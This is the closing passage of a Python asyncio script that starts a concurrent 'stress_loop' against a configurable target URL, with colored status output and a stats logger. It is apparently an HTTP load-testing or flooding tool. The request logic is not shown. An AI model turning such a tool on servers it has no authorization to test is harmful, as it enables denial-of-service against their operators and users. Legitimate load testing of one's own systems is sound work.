    async with aiohttp.ClientSession(connector=connector) as session:
        scheduler = await aiojobs.create_scheduler()
        print(
            f"[{Fore.GREEN}STARTING{Style.RESET_ALL}] 🚀 Target: {target_url} | Concurrency: {concurrency}"
        )
        await asyncio.gather(
            stress_loop(session, scheduler, target_url, stats, concurrency),
            stat_logger(stats))


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n[{Fore.YELLOW}STOPPED{Style.RESET_ALL}] User interrupted.")
